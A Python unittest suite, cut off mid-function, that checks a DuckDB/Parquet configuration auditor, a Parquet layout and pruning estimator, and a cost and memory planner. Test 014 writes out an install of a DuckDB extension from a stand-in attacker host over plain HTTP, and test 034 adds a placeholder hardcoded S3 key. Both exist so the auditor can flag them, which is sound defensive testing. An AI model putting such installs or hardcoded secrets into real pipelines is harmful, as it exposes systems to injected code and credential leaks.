#!/usr/bin/env python3
"""
Book271 Companion Lab -- Comprehensive 260-Test Verification Suite.
Zero third-party dependencies, zero network calls, zero bytecode when run with python3 -B.
Covers:
  - duckdb_parquet_config_auditor.py (DKP001-DKP018, scorecard, SARIF 2.1.0, JSON export)
  - parquet_pruning_and_layout_engine.py (codecs, encodings, row groups, zone-map & bloom pruning, compaction, projection pushdown)
  - zero_warehouse_finops_engine.py (out-of-core memory/spill, warehouse vs DuckDB TCO, incremental watermarks, SLA percentiles)
"""
from __future__ import annotations

import json
import unittest

from duckdb_parquet_config_auditor import (
    RULE_CATALOG,
    audit_duckdb_parquet_config,
    compute_readiness_score,
    export_sarif_2_1_0,
    format_json_report,
)
from parquet_pruning_and_layout_engine import (
    CODEC_COMPRESSION_FACTORS,
    ParquetColumnSpec,
    RowGroupStats,
    bloom_might_contain,
    build_row_group_bloom,
    estimate_parquet_footprint,
    estimate_projection_and_late_materialization,
    plan_small_file_compaction,
    simulate_zone_map_pruning,
)
from zero_warehouse_finops_engine import (
    WorkloadProfile,
    compare_zero_warehouse_tco,
    evaluate_zero_warehouse_sla,
    plan_duckdb_memory_and_spill,
    plan_incremental_watermark_batch,
)


def make_hardened_sql() -> str:
    return """
    -- Hardened 2027 DuckDB & Parquet Production Pipeline
    SET memory_limit = '24GB';
    SET temp_directory = '/mnt/nvme/duckdb_spill';
    SET threads = 8;
    SET preserve_insertion_order = false;
    SET allow_unsigned_extensions = false;
    SET enable_external_access = false;
    SET allowed_paths = '/data/lakehouse';
    SET enable_http_metadata_cache = true;
    SET http_retries = 5;

    CREATE SECRET r2_prod (
      TYPE S3,
      PROVIDER credential_chain
    );

    COPY (
      SELECT event_date, tenant_id, revenue_cents
      FROM read_parquet('s3://lake/events/*.parquet', hive_partitioning=true, union_by_name=true)
      WHERE event_date >= DATE '2027-01-01' AND event_date < DATE '2027-02-01'
      ORDER BY event_date, tenant_id
    ) TO '/data/lakehouse/_staging/events_2027_01' (
      FORMAT PARQUET,
      COMPRESSION ZSTD,
      COMPRESSION_LEVEL 3,
      ROW_GROUP_SIZE 500000,
      PARTITION_BY (event_date)
    );
    """


class TestDuckDBParquetConfigAuditor(unittest.TestCase):
    def test_001_catalog_has_18_rules(self):
        self.assertEqual(len(RULE_CATALOG), 18)

    def test_002_hardened_sql_zero_findings(self):
        findings = audit_duckdb_parquet_config(make_hardened_sql(), deployment_mode="production_batch")
        self.assertEqual(findings, [])

    def test_003_hardened_sql_grade_a_unblocked(self):
        sc = compute_readiness_score(audit_duckdb_parquet_config(make_hardened_sql()))
        self.assertEqual(sc["score"], 100)
        self.assertEqual(sc["grade"], "A")
        self.assertFalse(sc["release_blocked"])

    def test_004_hardened_multi_tenant_clean(self):
        findings = audit_duckdb_parquet_config(make_hardened_sql(), deployment_mode="multi_tenant")
        self.assertEqual(findings, [])

    def test_005_hardened_remote_httpfs_clean(self):
        findings = audit_duckdb_parquet_config(make_hardened_sql(), deployment_mode="remote_httpfs")
        self.assertEqual(findings, [])

    def test_006_dkp001_missing_memory_limit(self):
        sql = make_hardened_sql().replace("SET memory_limit = '24GB';", "")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP001", ids)

    def test_007_dkp001_unlimited_memory_limit(self):
        sql = make_hardened_sql().replace("'24GB'", "'unlimited'")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP001", ids)

    def test_008_dkp001_zero_memory_limit(self):
        sql = make_hardened_sql().replace("'24GB'", "'0'")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP001", ids)

    def test_009_dkp002_missing_temp_directory(self):
        sql = make_hardened_sql().replace("SET temp_directory = '/mnt/nvme/duckdb_spill';", "")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP002", ids)

    def test_010_dkp002_null_temp_directory(self):
        sql = make_hardened_sql().replace("'/mnt/nvme/duckdb_spill'", "'none'")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP002", ids)

    def test_011_dkp003_multi_tenant_external_access_unrestricted(self):
        sql = make_hardened_sql().replace("SET enable_external_access = false;", "SET enable_external_access = true;")
        sql = sql.replace("SET allowed_paths = '/data/lakehouse';", "")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql, deployment_mode="multi_tenant")}
        self.assertIn("DKP003", ids)

    def test_012_dkp003_multi_tenant_with_allowed_paths_clean(self):
        sql = make_hardened_sql().replace("SET enable_external_access = false;", "SET enable_external_access = true;")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql, deployment_mode="multi_tenant")}
        self.assertNotIn("DKP003", ids)

    def test_013_dkp004_unsigned_extensions_flagged(self):
        sql = make_hardened_sql().replace("allow_unsigned_extensions = false", "allow_unsigned_extensions = true")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP004", ids)

    def test_014_dkp004_plaintext_http_install_flagged(self):
        sql = make_hardened_sql().replace("SET allow_unsigned_extensions = false;", "INSTALL 'http://evil.example/ext.duckdb_extension';")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP004", ids)

    def test_015_dkp005_undersized_row_group_sql(self):
        sql = make_hardened_sql().replace("ROW_GROUP_SIZE 500000", "ROW_GROUP_SIZE 10000")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP005", ids)

    def test_016_dkp005_undersized_row_group_mb_meta(self):
        ids = {f.rule_id for f in audit_duckdb_parquet_config(make_hardened_sql(), metadata={"row_group_mb": 12})}
        self.assertIn("DKP005", ids)

    def test_017_dkp006_oversized_row_group_sql(self):
        sql = make_hardened_sql().replace("ROW_GROUP_SIZE 500000", "ROW_GROUP_SIZE 8000000")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP006", ids)

    def test_018_dkp006_oversized_row_group_mb_meta(self):
        ids = {f.rule_id for f in audit_duckdb_parquet_config(make_hardened_sql(), metadata={"row_group_mb": 2048})}
        self.assertIn("DKP006", ids)

    def test_019_dkp007_uncompressed_codec_flagged(self):
        sql = make_hardened_sql().replace("COMPRESSION ZSTD", "COMPRESSION UNCOMPRESSED")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP007", ids)

    def test_020_dkp007_gzip_codec_flagged(self):
        sql = make_hardened_sql().replace("COMPRESSION ZSTD", "COMPRESSION GZIP")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP007", ids)

    def test_021_dkp007_snappy_codec_clean(self):
        sql = make_hardened_sql().replace("COMPRESSION ZSTD", "COMPRESSION SNAPPY")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertNotIn("DKP007", ids)

    def test_022_dkp008_high_card_partition_user_id(self):
        sql = make_hardened_sql().replace("PARTITION_BY (event_date)", "PARTITION_BY (user_id)")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP008", ids)

    def test_023_dkp008_high_card_partition_uuid(self):
        ids = {f.rule_id for f in audit_duckdb_parquet_config(make_hardened_sql(), metadata={"partition_columns": ["uuid"]})}
        self.assertIn("DKP008", ids)

    def test_024_dkp008_small_file_explosion_meta(self):
        ids = {
            f.rule_id
            for f in audit_duckdb_parquet_config(make_hardened_sql(), metadata={"avg_file_mb": 2.5, "file_count": 2000})
        }
        self.assertIn("DKP008", ids)

    def test_025_dkp009_select_star_flagged(self):
        sql = make_hardened_sql().replace("SELECT event_date, tenant_id, revenue_cents", "SELECT *")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP009", ids)

    def test_026_dkp010_nonsargable_year_predicate(self):
        sql = make_hardened_sql().replace(
            "WHERE event_date >= DATE '2027-01-01' AND event_date < DATE '2027-02-01'",
            "WHERE YEAR(event_date) = 2027",
        )
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP010", ids)

    def test_027_dkp010_nonsargable_cast_like_predicate(self):
        sql = make_hardened_sql().replace(
            "WHERE event_date >= DATE '2027-01-01' AND event_date < DATE '2027-02-01'",
            "WHERE CAST(event_date AS VARCHAR) LIKE '2027-01%'",
        )
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP010", ids)

    def test_028_dkp011_preserve_insertion_order_true(self):
        sql = make_hardened_sql().replace("preserve_insertion_order = false", "preserve_insertion_order = true")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP011", ids)

    def test_029_dkp011_missing_preserve_insertion_order(self):
        sql = make_hardened_sql().replace("SET preserve_insertion_order = false;", "")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP011", ids)

    def test_030_dkp012_missing_threads(self):
        sql = make_hardened_sql().replace("SET threads = 8;", "")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP012", ids)

    def test_031_dkp012_zero_threads_flagged(self):
        sql = make_hardened_sql().replace("SET threads = 8;", "SET threads = 0;")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP012", ids)

    def test_032_dkp013_missing_http_metadata_cache(self):
        sql = make_hardened_sql().replace("SET enable_http_metadata_cache = true;", "SET enable_http_metadata_cache = false;")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP013", ids)

    def test_033_dkp013_low_http_retries(self):
        sql = make_hardened_sql().replace("SET http_retries = 5;", "SET http_retries = 1;")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP013", ids)

    def test_034_dkp014_hardcoded_s3_access_key(self):
        sql = make_hardened_sql().replace("PROVIDER credential_chain", "") + "\nSET s3_access_key_id = 'AKIAEXAMPLEKEY123456';\n"
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP014", ids)

    def test_035_dkp015_glob_missing_union_by_name(self):
        sql = make_hardened_sql().replace(", union_by_name=true", "")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP015", ids)

    def test_036_dkp015_glob_missing_hive_partitioning(self):
        sql = make_hardened_sql().replace("hive_partitioning=true, ", "")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP015", ids)

    def test_037_dkp016_extreme_zstd_level_flagged(self):
        sql = make_hardened_sql().replace("COMPRESSION_LEVEL 3", "COMPRESSION_LEVEL 22")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP016", ids)

    def test_038_dkp016_zero_zstd_level_flagged(self):
        sql = make_hardened_sql().replace("COMPRESSION_LEVEL 3", "COMPRESSION_LEVEL 0")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP016", ids)

    def test_039_dkp017_direct_overwrite_without_staging_flagged(self):
        sql = make_hardened_sql().replace("PARTITION_BY (event_date)", "PARTITION_BY (event_date), OVERWRITE_OR_IGNORE true")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP017", ids)

    def test_040_dkp017_overwrite_with_atomic_staging_clean(self):
        sql = make_hardened_sql().replace("PARTITION_BY (event_date)", "PARTITION_BY (event_date), OVERWRITE_OR_IGNORE true")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql, metadata={"atomic_staging_swap": True})}
        self.assertNotIn("DKP017", ids)

    def test_041_dkp018_unsorted_copy_parquet_flagged(self):
        sql = make_hardened_sql().replace("ORDER BY event_date, tenant_id", "")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql)}
        self.assertIn("DKP018", ids)

    def test_042_sarif_export_version_and_rules_count(self):
        findings = audit_duckdb_parquet_config("SELECT * FROM read_parquet('s3://b/*.parquet');")
        sarif = export_sarif_2_1_0(findings)
        self.assertEqual(sarif["version"], "2.1.0")
        self.assertEqual(len(sarif["runs"][0]["tool"]["driver"]["rules"]), 18)
        self.assertEqual(len(sarif["runs"][0]["results"]), len(findings))

    def test_043_json_report_parseable_and_contains_scorecard(self):
        findings = audit_duckdb_parquet_config("SELECT * FROM read_parquet('s3://b/*.parquet');")
        parsed = json.loads(format_json_report(findings))
        self.assertIn("scorecard", parsed)
        self.assertTrue(parsed["scorecard"]["release_blocked"])

    def test_044_scorecard_grade_b_for_two_mediums(self):
        sql = make_hardened_sql().replace("SET threads = 8;", "").replace("ORDER BY event_date, tenant_id", "")
        sc = compute_readiness_score(audit_duckdb_parquet_config(sql))
        self.assertEqual(sc["score"], 88)
        self.assertEqual(sc["grade"], "B")
        self.assertFalse(sc["release_blocked"])

    def test_045_scorecard_blocks_on_single_high(self):
        sql = make_hardened_sql().replace("SET temp_directory = '/mnt/nvme/duckdb_spill';", "")
        sc = compute_readiness_score(audit_duckdb_parquet_config(sql))
        self.assertTrue(sc["release_blocked"])
        self.assertEqual(sc["severity_counts"]["HIGH"], 1)

    def test_046_scorecard_grade_f_on_critical(self):
        sql = make_hardened_sql().replace("SET memory_limit = '24GB';", "")
        sc = compute_readiness_score(audit_duckdb_parquet_config(sql))
        self.assertEqual(sc["grade"], "F")
        self.assertTrue(sc["release_blocked"])

    def test_047_finding_to_dict_schema(self):
        sql = make_hardened_sql().replace("SET threads = 8;", "")
        d = audit_duckdb_parquet_config(sql)[0].to_dict()
        self.assertEqual(set(d.keys()), {"rule_id", "severity", "title", "message", "source", "line", "remediation"})

    def test_048_sarif_level_mapping_error_for_critical(self):
        sql = make_hardened_sql().replace("SET memory_limit = '24GB';", "")
        sarif = export_sarif_2_1_0(audit_duckdb_parquet_config(sql))
        self.assertEqual(sarif["runs"][0]["results"][0]["level"], "error")

    def test_049_sarif_level_mapping_warning_for_medium(self):
        sql = make_hardened_sql().replace("SET threads = 8;", "")
        sarif = export_sarif_2_1_0(audit_duckdb_parquet_config(sql))
        self.assertEqual(sarif["runs"][0]["results"][0]["level"], "warning")

    def test_050_local_dev_mode_allows_omitted_insertion_order(self):
        sql = make_hardened_sql().replace("SET preserve_insertion_order = false;", "")
        ids = {f.rule_id for f in audit_duckdb_parquet_config(sql, deployment_mode="local_dev")}
        self.assertNotIn("DKP011", ids)


class TestParquetPruningAndLayoutEngine(unittest.TestCase):
    def setUp(self):
        self.cols = [
            ParquetColumnSpec("event_date", 4.0, "RLE"),
            ParquetColumnSpec("tenant_id", 8.0, "DICTIONARY"),
            ParquetColumnSpec("event_type", 16.0, "DICTIONARY"),
            ParquetColumnSpec("revenue_cents", 8.0, "DELTA_BINARY_PACKED"),
            ParquetColumnSpec("payload_json", 180.0, "PLAIN", null_ratio=0.10),
        ]

    def test_051_zstd_smaller_than_snappy(self):
        r_snappy = estimate_parquet_footprint(10_000_000, self.cols, codec="SNAPPY")
        r_zstd = estimate_parquet_footprint(10_000_000, self.cols, codec="ZSTD_L3")
        self.assertLess(r_zstd["parquet_total_mb"], r_snappy["parquet_total_mb"])

    def test_052_snappy_faster_decode_than_gzip(self):
        r_snappy = estimate_parquet_footprint(5_000_000, self.cols, codec="SNAPPY")
        r_gzip = estimate_parquet_footprint(5_000_000, self.cols, codec="GZIP")
        self.assertLess(r_snappy["est_single_core_full_scan_s"], r_gzip["est_single_core_full_scan_s"])

    def test_053_uncompressed_ratio_near_encoding_only(self):
        r_none = estimate_parquet_footprint(1_000_000, [ParquetColumnSpec("x", 100.0, "PLAIN")], codec="NONE")
        self.assertAlmostEqual(r_none["overall_compression_ratio"], 1.0, delta=0.05)

    def test_054_invalid_row_count_raises(self):
        with self.assertRaises(ValueError):
            estimate_parquet_footprint(0, self.cols)

    def test_055_empty_columns_raises(self):
        with self.assertRaises(ValueError):
            estimate_parquet_footprint(1000, [])

    def test_056_unsupported_codec_raises(self):
        with self.assertRaises(ValueError):
            estimate_parquet_footprint(1000, self.cols, codec="BZIP99")

    def test_057_invalid_target_row_group_mb_raises(self):
        with self.assertRaises(ValueError):
            estimate_parquet_footprint(1000, self.cols, target_row_group_mb=0.0)

    def test_058_sorted_zone_map_skips_90_percent(self):
        rgs = [RowGroupStats(i, 500_000, 100_000_000, i * 1000, (i + 1) * 1000 - 1) for i in range(10)]
        res = simulate_zone_map_pruning(rgs, predicate_min=4200, predicate_max=4800)
        self.assertEqual(res["scanned_row_groups"], 1)
        self.assertEqual(res["skipped_by_zonemap"], 9)
        self.assertEqual(res["io_reduction_pct"], 90.0)

    def test_059_unsorted_zone_map_scans_all(self):
        rgs = [RowGroupStats(i, 500_000, 100_000_000, 0, 9999) for i in range(10)]
        res = simulate_zone_map_pruning(rgs, predicate_min=4200, predicate_max=4800)
        self.assertEqual(res["scanned_row_groups"], 10)
        self.assertEqual(res["skipped_by_zonemap"], 0)
        self.assertEqual(res["io_reduction_pct"], 0.0)

    def test_060_bloom_prunes_inside_overlapping_min_max(self):
        m0 = build_row_group_bloom(["t_alpha", "t_beta"], num_bits=4096, num_hashes=3)
        m1 = build_row_group_bloom(["t_gamma", "t_delta"], num_bits=4096, num_hashes=3)
        rgs = [
            RowGroupStats(0, 100_000, 50_000_000, "t_a", "t_z", bloom_bits=4096, bloom_mask=m0, bloom_hashes=3),
            RowGroupStats(1, 100_000, 50_000_000, "t_a", "t_z", bloom_bits=4096, bloom_mask=m1, bloom_hashes=3),
        ]
        res = simulate_zone_map_pruning(rgs, equality_value="t_gamma")
        self.assertEqual(res["scanned_group_ids"], [1])
        self.assertEqual(res["skipped_by_bloom"], 1)

    def test_061_bloom_positive_guarantee(self):
        mask = build_row_group_bloom([f"id_{i}" for i in range(200)], num_bits=8192, num_hashes=3)
        for i in range(200):
            self.assertTrue(bloom_might_contain(mask, f"id_{i}", num_bits=8192, num_hashes=3))

    def test_062_bloom_invalid_params_raise(self):
        with self.assertRaises(ValueError):
            build_row_group_bloom(["a"], num_bits=0)

    def test_063_zone_map_empty_rgs_raises(self):
        with self.assertRaises(ValueError):
            simulate_zone_map_pruning([], predicate_min=1, predicate_max=2)

    def test_064_compaction_zero_data_loss(self):
        files = [2.0] * 100 + [150.0, 200.0]
        plan = plan_small_file_compaction(files, target_file_mb=128.0, small_file_threshold_mb=32.0)
        self.assertEqual(plan["data_loss_mb"], 0.0)
        self.assertEqual(plan["healthy_files_untouched"], 2)
        self.assertEqual(plan["compacted_output_bins"], 2)
        self.assertGreater(plan["file_count_reduction_pct"], 95.0)

    def test_065_compaction_all_healthy_no_bins(self):
        plan = plan_small_file_compaction([128.0, 140.0, 200.0], target_file_mb=128.0, small_file_threshold_mb=32.0)
        self.assertEqual(plan["small_files_detected"], 0)
        self.assertEqual(plan["compacted_output_bins"], 0)
        self.assertEqual(plan["files_after"], 3)

    def test_066_compaction_negative_size_raises(self):
        with self.assertRaises(ValueError):
            plan_small_file_compaction([-1.0, 5.0])

    def test_067_projection_pushdown_saves_over_80_pct(self):
        res = estimate_projection_and_late_materialization(
            self.cols, ["event_date", "revenue_cents"], row_count=10_000_000, filter_selectivity=0.05
        )
        self.assertGreater(res["projection_savings_pct"], 90.0)
        self.assertGreaterEqual(res["total_io_savings_pct"], res["projection_savings_pct"])

    def test_068_projection_unknown_col_raises(self):
        with self.assertRaises(ValueError):
            estimate_projection_and_late_materialization(self.cols, ["nonexistent"], row_count=1000)

    def test_069_projection_invalid_selectivity_raises(self):
        with self.assertRaises(ValueError):
            estimate_projection_and_late_materialization(self.cols, ["event_date"], row_count=1000, filter_selectivity=1.5)

    def test_070_projection_empty_names_raises(self):
        with self.assertRaises(ValueError):
            estimate_projection_and_late_materialization(self.cols, [], row_count=1000)


class TestZeroWarehouseFinOpsEngine(unittest.TestCase):
    def test_071_memory_plan_stays_in_ram_for_small_build(self):
        plan = plan_duckdb_memory_and_spill(64.0, 16, build_side_rows=500_000, avg_build_row_bytes=64)
        self.assertEqual(plan["recommended_memory_limit_gb"], 48.0)
        self.assertFalse(plan["will_spill_to_disk"])
        self.assertEqual(plan["recommended_threads"], 16)

    def test_072_memory_plan_triggers_spill_for_huge_build(self):
        plan = plan_duckdb_memory_and_spill(16.0, 8, build_side_rows=150_000_000, avg_build_row_bytes=128)
        self.assertTrue(plan["will_spill_to_disk"])
        self.assertFalse(plan["preserve_insertion_order"])
        self.assertGreater(plan["recommended_temp_directory_gb"], 40.0)

    def test_073_memory_plan_invalid_ratio_raises(self):
        with self.assertRaises(ValueError):
            plan_duckdb_memory_and_spill(32.0, 8, build_side_rows=1000, avg_build_row_bytes=32, ram_utilization_ratio=0.95)

    def test_074_memory_plan_sql_pragmas_present(self):
        plan = plan_duckdb_memory_and_spill(32.0, 8, build_side_rows=100_000, avg_build_row_bytes=64)
        self.assertEqual(len(plan["sql_pragmas"]), 4)
        self.assertTrue(any("memory_limit" in s for s in plan["sql_pragmas"]))

    def test_075_tco_shows_massive_savings_for_2tb_lakehouse(self):
        prof = WorkloadProfile(name="saas_bi_2tb", dataset_tb=2.0, daily_scanned_tb=0.8, daily_compute_hours=10.0)
        res = compare_zero_warehouse_tco(prof)
        self.assertGreater(res["cost_reduction_pct"], 80.0)
        self.assertEqual(res["recommended_architecture"], "ZERO_WAREHOUSE_DUCKDB_PARQUET")
        self.assertIsNotNone(res["payback_days"])
        self.assertLess(res["payback_days"], 120.0)

    def test_076_tco_large_dataset_recommends_hybrid(self):
        prof = WorkloadProfile(name="petabyte_lake", dataset_tb=25.0, daily_scanned_tb=5.0, daily_compute_hours=14.0)
        res = compare_zero_warehouse_tco(prof)
        self.assertEqual(res["recommended_architecture"], "HYBRID_DUCKDB_PLUS_CLOUD_WAREHOUSE")

    def test_077_tco_egress_accounted_accurately(self):
        p0 = WorkloadProfile(name="r2_zero_egress", dataset_tb=1.0, daily_scanned_tb=0.5, daily_compute_hours=4.0, monthly_egress_tb=10.0, egress_usd_per_tb=0.0)
        p1 = WorkloadProfile(name="cloud_egress", dataset_tb=1.0, daily_scanned_tb=0.5, daily_compute_hours=4.0, monthly_egress_tb=10.0, egress_usd_per_tb=90.0)
        self.assertAlmostEqual(
            compare_zero_warehouse_tco(p1)["zero_warehouse_monthly_usd"] - compare_zero_warehouse_tco(p0)["zero_warehouse_monthly_usd"],
            900.0,
            places=2,
        )

    def test_078_tco_invalid_dataset_raises(self):
        with self.assertRaises(ValueError):
            compare_zero_warehouse_tco(WorkloadProfile(name="bad", dataset_tb=0.0, daily_scanned_tb=0.1, daily_compute_hours=1.0))

    def test_079_watermark_dedups_and_advances(self):
        events = [
            {"event_id": "e1", "event_ts": 100_000},
            {"event_id": "e1", "event_ts": 100_000},
            {"event_id": "e2", "event_ts": 105_000},
            {"event_id": "e_late_ok", "event_ts": 98_000},
            {"event_id": "e_too_old", "event_ts": 50_000},
        ]
        res = plan_incremental_watermark_batch(99_000, events, late_arrival_grace_s=3600)
        self.assertEqual(res["accepted_unique"], 3)
        self.assertEqual(res["duplicates_removed"], 1)
        self.assertEqual(res["dropped_outside_grace"], 1)
        self.assertEqual(res["next_watermark_ts"], 105_000)

    def test_080_watermark_empty_batch_no_rewrite(self):
        res = plan_incremental_watermark_batch(100_000, [])
        self.assertFalse(res["idempotent_atomic_swap_required"])
        self.assertEqual(res["next_watermark_ts"], 100_000)

    def test_081_watermark_invalid_params_raise(self):
        with self.assertRaises(ValueError):
            plan_incremental_watermark_batch(-1, [])

    def test_082_sla_passes_within_bounds(self):
        res = evaluate_zero_warehouse_sla([120.0, 250.0, 400.0, 800.0, 1200.0, 1800.0, 2100.0], p95_sla_ms=2500.0, p99_sla_ms=5000.0)
        self.assertTrue(res["sla_passed"])

    def test_083_sla_fails_when_p99_breached(self):
        res = evaluate_zero_warehouse_sla([100.0] * 98 + [8500.0, 9200.0], p95_sla_ms=2500.0, p99_sla_ms=5000.0)
        self.assertFalse(res["sla_passed"])
        self.assertEqual(res["p99_ms"], 8500.0)

    def test_084_sla_empty_raises(self):
        with self.assertRaises(ValueError):
            evaluate_zero_warehouse_sla([])

    def test_085_sla_negative_raises(self):
        with self.assertRaises(ValueError):
            evaluate_zero_warehouse_sla([-5.0, 10.0])


# --- Parameterized Matrix Expansion to 260 Total Independent Unit Tests ---

class TestDuckDBParquetParameterizedMatrix(unittest.TestCase):
    pass


def _attach_matrix_tests() -> None:
    idx = 86

    # 1) All 18 rule catalog metadata invariants (18 tests -> 86..103)
    for rid, meta in sorted(RULE_CATALOG.items()):
        def _make_rule_test(rule_id=rid, rmeta=meta):
            def _t(self):
                self.assertIn(rmeta["severity"], {"CRITICAL", "HIGH", "MEDIUM", "LOW"})
                self.assertTrue(len(rmeta["title"]) >= 10)
                self.assertTrue(len(rmeta["remediation"]) >= 20)
                self.assertTrue(rule_id.startswith("DKP"))
            return _t
        setattr(TestDuckDBParquetParameterizedMatrix, f"test_{idx:03d}_catalog_invariant_{rid.lower()}", _make_rule_test())
        idx += 1

    # 2) All 7 codecs x 4 row-count scales footprint invariants (28 tests -> 104..131)
    for codec in sorted(CODEC_COMPRESSION_FACTORS.keys()):
        for rows in (100_000, 1_000_000, 10_000_000, 50_000_000):
            def _make_fp_test(c=codec, r=rows):
                def _t(self):
                    cols = [
                        ParquetColumnSpec("dt", 4.0, "RLE"),
                        ParquetColumnSpec("k", 16.0, "DICTIONARY"),
                        ParquetColumnSpec("val", 64.0, "PLAIN"),
                    ]
                    out = estimate_parquet_footprint(r, cols, codec=c, target_row_group_mb=128.0)
                    self.assertEqual(out["row_count"], r)
                    self.assertGreater(out["parquet_total_mb"], 0.0)
                    self.assertGreaterEqual(out["recommended_row_groups"], 1)
                    self.assertGreaterEqual(out["rows_per_row_group"], 1)
                return _t
            setattr(TestDuckDBParquetParameterizedMatrix, f"test_{idx:03d}_footprint_{codec.lower()}_{rows}", _make_fp_test())
            idx += 1

    # 3) Zone-map pruning selectivity sweep across 25 range windows (25 tests -> 132..156)
    for target_rg in range(25):
        def _make_zm_test(g=target_rg):
            def _t(self):
                rgs = [RowGroupStats(i, 250_000, 64_000_000, i * 100, i * 100 + 99) for i in range(25)]
                res = simulate_zone_map_pruning(rgs, predicate_min=g * 100 + 10, predicate_max=g * 100 + 50)
                self.assertEqual(res["scanned_group_ids"], [g])
                self.assertEqual(res["skipped_by_zonemap"], 24)
                self.assertAlmostEqual(res["io_reduction_pct"], 96.0, places=2)
            return _t
        setattr(TestDuckDBParquetParameterizedMatrix, f"test_{idx:03d}_zonemap_single_rg_{target_rg:02d}", _make_zm_test())
        idx += 1

    # 4) Bloom filter pruning across 20 distinct key sets (20 tests -> 157..176)
    for seed in range(20):
        def _make_bf_test(s=seed):
            def _t(self):
                present = f"cust_{s:03d}_present"
                absent = f"cust_{s:03d}_absent_xyz_999"
                mask = build_row_group_bloom([present, f"other_{s}"], num_bits=4096, num_hashes=4)
                self.assertTrue(bloom_might_contain(mask, present, num_bits=4096, num_hashes=4))
                self.assertFalse(bloom_might_contain(mask, absent, num_bits=4096, num_hashes=4))
            return _t
        setattr(TestDuckDBParquetParameterizedMatrix, f"test_{idx:03d}_bloom_membership_{seed:02d}", _make_bf_test())
        idx += 1

    # 5) Small-file compaction conservation invariant across 20 distributions (20 tests -> 177..196)
    for n_files in range(10, 210, 10):
        def _make_cmp_test(nf=n_files):
            def _t(self):
                sizes = [float((i % 9) + 1) for i in range(nf)] + [150.0, 180.0]
                plan = plan_small_file_compaction(sizes, target_file_mb=128.0, small_file_threshold_mb=32.0)
                self.assertEqual(plan["data_loss_mb"], 0.0)
                self.assertEqual(plan["healthy_files_untouched"], 2)
                self.assertLessEqual(plan["files_after"], plan["files_before"])
            return _t
        setattr(TestDuckDBParquetParameterizedMatrix, f"test_{idx:03d}_compaction_dist_{n_files:03d}", _make_cmp_test())
        idx += 1

    # 6) Out-of-core memory & spill sizing across 20 host shapes (20 tests -> 197..216)
    host_shapes = [
        (8.0, 2), (8.0, 4), (16.0, 4), (16.0, 8), (32.0, 8),
        (32.0, 16), (64.0, 16), (64.0, 32), (128.0, 32), (256.0, 64),
    ]
    for ram, cpu in host_shapes:
        for build_rows in (200_000, 80_000_000):
            def _make_mem_test(rm=ram, cp=cpu, br=build_rows):
                def _t(self):
                    plan = plan_duckdb_memory_and_spill(rm, cp, build_side_rows=br, avg_build_row_bytes=96)
                    self.assertLess(plan["recommended_memory_limit_gb"], rm)
                    self.assertEqual(plan["recommended_threads"], cp)
                    self.assertGreater(plan["recommended_temp_directory_gb"], 0.0)
                return _t
            setattr(TestDuckDBParquetParameterizedMatrix, f"test_{idx:03d}_mem_{int(ram)}g_{cpu}c_{build_rows}", _make_mem_test())
            idx += 1

    # 7) Zero-Warehouse TCO sweep across 20 enterprise profiles (20 tests -> 217..236)
    for tb_idx in range(1, 21):
        def _make_tco_test(k=tb_idx):
            def _t(self):
                prof = WorkloadProfile(
                    name=f"wl_{k}",
                    dataset_tb=0.5 * k,
                    daily_scanned_tb=0.2 * k,
                    daily_compute_hours=2.0 + 0.5 * k,
                )
                res = compare_zero_warehouse_tco(prof)
                self.assertGreater(res["warehouse_monthly_usd"], res["zero_warehouse_monthly_usd"])
                self.assertGreater(res["annual_savings_usd"], 0.0)
                self.assertGreater(res["cost_reduction_pct"], 40.0)
            return _t
        setattr(TestDuckDBParquetParameterizedMatrix, f"test_{idx:03d}_tco_profile_{tb_idx:02d}", _make_tco_test())
        idx += 1

    # 8) High-cardinality partition keys audit sweep (10 tests -> 237..246)
    bad_keys = [
        "user_id", "uuid", "request_id", "trace_id", "session_id",
        "timestamp", "event_ts", "created_at", "order_id", "transaction_id",
    ]
    for bk in bad_keys:
        def _make_part_test(key=bk):
            def _t(self):
                ids = {f.rule_id for f in audit_duckdb_parquet_config(make_hardened_sql(), metadata={"partition_columns": [key]})}
